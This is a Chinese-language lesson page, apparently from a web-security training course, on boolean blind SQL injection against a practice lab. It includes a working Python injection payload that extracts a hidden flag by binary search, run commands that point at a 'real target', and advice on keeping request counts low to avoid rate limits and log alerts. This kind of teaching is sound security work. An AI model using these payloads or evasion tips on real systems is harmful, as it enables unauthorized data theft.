---
slug: sqli-blind
order: 3
title: 布尔盲注：把回显变成问答
minutes: 12
script: scripts/python/03_sqli_blind.py
labs: blind-sqli
tags: SQLi, 盲注, 二分法
summary: 接口不返回数据时，用布尔条件构造真假问题，再通过二分法逐字符还原隐藏值。
---

## 学习目标

- 理解布尔盲注的真假判定：响应有商品 / 无商品；
- 使用二分法减少请求次数；
- 为真实目标设计延迟、重试和请求计数。

## 运行

```bash
python scripts/python/03_sqli_blind.py --delay 0
# 真实目标建议：
python scripts/python/03_sqli_blind.py --base-url https://target.starport.internal --delay 0.2
```

脚本会先求长度，再逐位求 ASCII 码，最后输出完整 flag 与请求总数。

## 核心思路

```python
def greater(self, expression, number):
    payload = f"hardware' AND {expression} > {number} -- "
    response = self.session.get(f"{self.base}/api/products", params={"category": payload}, timeout=self.timeout)
    return len(response.json().get("items", [])) > 0
```

判定函数把响应的“是否有商品”作为数据库命题的真假。`solve_int` 在 `[32, 126]` 上二分，每个字符约 7 个请求；长度也通过二分得到。

## 为什么要二分

线性尝试每个字符需要 95 次请求/位，二分只需要约 7 次。真实目标上，请求越少，越不容易触发速率限制和日志告警，也能明显缩短脚本运行时间。

## 工程化提醒

- 给每个请求设置超时；对网络错误做有限重试；
- `--delay` 用于降低请求速率，默认值为 0 只是为了本地靶场速度；
- 把 oracle 判定与字符恢复分离，方便替换成时间盲注或不同数据库函数；
- 不要假设所有字符都在 ASCII 32–126，真实数据可能包含中文或多字节字符。

## 对应关卡

- [blind-sqli](#/labs/blind-sqli)

## 练习

1. 给 `greater()` 增加重试机制，并统计失败请求；
2. 只求 `length()` 与第一个字符，记录请求数；
3. 如果响应只通过时间延迟区分真假，脚本需要怎样改写？
